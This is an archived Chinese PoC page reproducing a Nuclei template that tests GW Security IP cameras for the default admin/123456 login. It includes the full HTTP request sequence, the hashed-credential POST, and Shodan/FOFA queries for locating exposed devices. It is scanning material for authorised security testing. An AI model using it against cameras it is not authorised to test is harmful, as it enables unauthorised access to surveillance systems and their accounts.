---
title: 'gw-security-camera-default-login: GW Security IP Camera - Default Login'
cve: ''
severity: 高危
type: ''
vendor: gwsecurity
product: ip_camera
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gw-security/gw-security-camera-default-login.yaml
biupoc_url: https://poc.biu.life/ti/9JrTZn9xz6OdqX-Iqyiv5FjY9OQggsSQNLyKEfkGdP-_wCQhaqYbc_VDuYu6h-X2t1bof_dDjQvwfJoEpV_6HPIsV4JpjkcLEjM_LsuV7hcJ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gw-security/gw-security-camera-default-login.yaml
---

# gw-security-camera-default-login: GW Security IP Camera - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9JrTZn9xz6OdqX-Iqyiv5FjY9OQggsSQNLyKEfkGdP-_wCQhaqYbc_VDuYu6h-X2t1bof_dDjQvwfJoEpV_6HPIsV4JpjkcLEjM_LsuV7hcJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ip_camera
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

GW Security IP cameras with unchanged default credentials allow authenticated access to their user configuration endpoint. This template checks encoded administrator credentials and looks for a user configuration response.

## PoC

```yaml
id: gw-security-camera-default-login

info:
  name: GW Security IP Camera - Default Login
  author: mr-pmillz
  severity: high
  description: |
    GW Security IP cameras with unchanged default credentials allow authenticated access to their user configuration endpoint. This template checks encoded administrator credentials and looks for a user configuration response.
  impact: |
    An attacker can retrieve camera account configuration and potentially obtain additional credentials from the response.
  remediation: |
    Change all default camera account passwords and restrict access to the management interface to trusted hosts.
  reference:
    - https://gwsecurityusa.com/wp-content/Firmware/Cameras/50-54-60-80%20Series%20IP%20Cameras/GW50-54-80%20Series%20Quick%20Guide%2020170619.pdf
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 3
    shodan-query: 'http.html:"GW Security"'
    fofa-query: 'body="GW Security"'
    vendor: gwsecurity
    product: ip_camera
  tags: default-login,gwsecurity,camera

variables:
  username: admin
  password: "123456"

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 302

        internal: true
      - type: regex
        part: header
        regex:
          - '(?im)^Location:\s*https?://[^/]+/login\.html\?t=[0-9]+'
        internal: true

    extractors:
      - type: regex
        part: header
        name: tid
        group: 1
        internal: true
        regex:
          - '[?&]t=([0-9]+)'

  - raw:
      - |
        GET /login.html?t={{tid}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body
        words:
          - 'GW Security'
        internal: true

  - raw:
      - |
        POST /goform/formLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&tid={{tid}}&access={{md5(tid + ':' + password)}}

    matchers:
      - type: status
        status:
          - 200
# digest: 4a0a00473045022072e9e22c448cd106915bbf15d23684e1c5cc92c0430169da0e455dad01c57223022100a0ba25a9815ee878248842aaaf20cc5279094bb608476e2935131e380819eb52:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gw-security-camera-default-login-gw-security-ip-camera-default-login.yaml`](../../pocs/2026/2026_gw-security-camera-default-login-gw-security-ip-camera-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gw-security/gw-security-camera-default-login.yaml
